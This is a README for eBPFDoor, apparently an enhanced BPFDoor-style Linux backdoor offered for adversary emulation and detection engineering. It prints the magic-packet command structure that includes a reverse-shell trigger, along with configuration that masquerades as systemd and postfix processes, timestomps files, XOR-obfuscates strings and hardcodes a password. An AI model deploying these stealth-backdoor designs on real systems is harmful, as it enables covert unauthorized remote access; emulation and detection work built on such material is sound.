# eBPFDoor
Enhanced BPFDoor for Adversary Emulation and Detection Engineering

## Disclaimer
> [!WARNING]
> This project and all associated materials are provided **strictly for authorized red teaming and educational purposes only**.
> 
> **Unauthorized engagements using this project and associated materials are strictly prohibited**. Unauthorized access on devices using this project and associated materials may cause serious legal consequences.

## Magic Packet
```cpp
enum COMMAND : uint32_t {
    SHELL   = 0x010,    // Reverse Shell
    CLOSE   = 0x020,    // Exit
    SLEEP   = 0x030,    // Sleep
    ALIVE   = 0x040,    // Ping
    SYNCR   = 0x060,    // Sync Seed for srand
};

#pragma pack(push, 1)
struct magic_packet {
    COMMAND         cmd;
    int             param_1;
    unsigned int    param_2;
    unsigned short  param_3;
    unsigned long   param_4;
    uint32_t        param_5;
    char            param_6[MAX_CMD_LEN];
} __attribute__((packed));
#pragma pack(pop)
```

## Configuration
```c
#define PID_PATH MDK_PRNG_XOR_OBFA("/tmp/.bpf.pid").c_str()
#define FILE_AM_TIME 1225394236
#define PROCESS_NAME MDK_PRNG_XOR_OBFA("/usr/lib/systemd/systemd")
#define FORK_PROCESS_NAME MDK_PRNG_XOR_OBFA("/usr/libexec/postfix/master")
#define PASSWORD MDK_PRNG_XOR_OBFA("justforfun")
#define MAX_CMD_LEN 1024
```

### 

## Build
```bash
# Compile Commands
make            # Default
make clean      # Cleanup
make strip      # Symbol Removal
make rebuild    # Build After Cleanup
```


## References
* [https://github.com/gwillgues/BPFDoor](https://github.com/gwillgues/BPFDoor)
* [https://github.com/libbpf/bpftool](https://github.com/libbpf/bpftool)
* [https://www.infradead.org/~mchehab/kernel_docs/networking/filter.html](https://www.infradead.org/~mchehab/kernel_docs/networking/filter.html)